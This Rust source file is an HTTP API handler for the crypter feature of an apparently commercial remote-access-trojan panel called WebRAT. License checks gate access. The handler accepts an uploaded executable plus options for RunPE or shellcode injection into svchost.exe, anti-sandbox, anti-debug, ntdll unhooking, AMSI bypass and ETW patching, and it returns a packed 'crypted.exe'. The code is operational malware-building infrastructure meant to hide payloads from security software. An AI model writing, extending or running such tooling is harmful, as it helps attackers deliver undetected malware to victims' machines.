use axum::{
    extract::{Multipart, State},
    http::{header, StatusCode},
    response::IntoResponse,
    Extension, Json,
};
use std::sync::Arc;
use tracing::{error, info};

use crate::api::auth;
use crate::crypter::{CryptMode, CryptRequest, EvasionOptions};
use crate::db::queries;
use crate::state::AppState;

/// Max upload size for crypter: 50 MB.
const MAX_UPLOAD_SIZE: usize = 50 * 1024 * 1024;

// ============================================================================
// POST /api/crypter/crypt — Crypt a PE file (requires rat_crypter tier)
// ============================================================================

pub async fn crypt_file(
    State(state): State<Arc<AppState>>,
    Extension(claims): Extension<auth::Claims>,
    mut multipart: Multipart,
) -> impl IntoResponse {
    // Tier gate: check operator tier
    let tier = match queries::get_operator_tier(&state.db, &claims.sub).await {
        Ok(t) => t,
        Err(e) => {
            error!("Failed to fetch operator tier: {}", e);
            return (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(serde_json::json!({"error": "internal error"})),
            ).into_response();
        }
    };

    // Admins can always use crypter
    if tier != "rat_crypter" && claims.role != "admin" {
        return (
            StatusCode::FORBIDDEN,
            Json(serde_json::json!({"error": "Crypter requires WebRAT + Crypter license"})),
        ).into_response();
    }

    // Parse multipart form fields
    let mut file_data: Option<Vec<u8>> = None;
    let mut mode = "runpe".to_string();
    let mut target_process = "C:\\Windows\\System32\\svchost.exe".to_string();
    let mut sleep_seconds: u32 = 0;
    let mut anti_sandbox = false;
    let mut anti_debug = false;
    let mut unhook_ntdll = false;
    let mut amsi_bypass = false;
    let mut etw_patch = false;

    while let Ok(Some(field)) = multipart.next_field().await {
        let name = field.name().unwrap_or("").to_string();
        match name.as_str() {
            "file" => {
                let bytes = field.bytes().await.unwrap_or_default();
                if bytes.len() > MAX_UPLOAD_SIZE {
                    return (
                        StatusCode::PAYLOAD_TOO_LARGE,
                        Json(serde_json::json!({"error": "file too large (max 50MB)"})),
                    ).into_response();
                }
                file_data = Some(bytes.to_vec());
            }
            "mode" => {
                if let Ok(text) = field.text().await {
                    mode = text;
                }
            }
            "target_process" => {
                if let Ok(text) = field.text().await {
                    if !text.is_empty() {
                        target_process = text;
                    }
                }
            }
            "sleep_seconds" => {
                if let Ok(text) = field.text().await {
                    sleep_seconds = text.parse().unwrap_or(0);
                }
            }
            "anti_sandbox" => {
                if let Ok(text) = field.text().await {
                    anti_sandbox = text == "true" || text == "1";
                }
            }
            "anti_debug" => {
                if let Ok(text) = field.text().await {
                    anti_debug = text == "true" || text == "1";
                }
            }
            "unhook_ntdll" => {
                if let Ok(text) = field.text().await {
                    unhook_ntdll = text == "true" || text == "1";
                }
            }
            "amsi_bypass" => {
                if let Ok(text) = field.text().await {
                    amsi_bypass = text == "true" || text == "1";
                }
            }
            "etw_patch" => {
                if let Ok(text) = field.text().await {
                    etw_patch = text == "true" || text == "1";
                }
            }
            _ => {}
        }
    }

    let payload = match file_data {
        Some(d) if !d.is_empty() => d,
        _ => {
            return (
                StatusCode::BAD_REQUEST,
                Json(serde_json::json!({"error": "no file uploaded"})),
            ).into_response();
        }
    };

    let crypt_mode = match mode.as_str() {
        "shellcode" => CryptMode::Shellcode,
        _ => CryptMode::RunPE,
    };

    let delayed_exec = sleep_seconds > 0;

    let crypt_req = CryptRequest {
        payload,
        mode: crypt_mode,
        evasion: EvasionOptions {
            anti_sandbox,
            anti_debug,
            unhook_ntdll,
            amsi_bypass,
            etw_patch,
            delayed_exec,
        },
        target_process,
        sleep_seconds,
    };

    info!(
        operator = %claims.sub,
        mode = %mode,
        payload_size = crypt_req.payload.len(),
        "Crypter request"
    );

    // Acquire build semaphore (shared with payload builder)
    let _permit = state.build_semaphore.acquire().await.map_err(|_| {
        (
            StatusCode::SERVICE_UNAVAILABLE,
            Json(serde_json::json!({"error": "build system busy"})),
        )
    });

    let stubs_dir = state.config.agent_source_dir.join("crypter_stubs");
    let output_dir = state.config.payloads_dir.clone();

    match crate::crypter::crypt(
        &crypt_req,
        &stubs_dir,
        &state.config.gcc_path,
        &output_dir,
    )
    .await
    {
        Ok(exe_bytes) => {
            info!(
                operator = %claims.sub,
                size = exe_bytes.len(),
                "Crypter build succeeded"
            );

            (
                StatusCode::OK,
                [
                    (header::CONTENT_TYPE, "application/octet-stream"),
                    (header::CONTENT_DISPOSITION, "attachment; filename=\"crypted.exe\""),
                    (header::CACHE_CONTROL, "no-store"),
                ],
                exe_bytes,
            ).into_response()
        }
        Err(e) => {
            error!(operator = %claims.sub, error = %e, "Crypter build failed");
            (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(serde_json::json!({"error": "Crypter build failed. Check server logs for details."})),
            ).into_response()
        }
    }
}
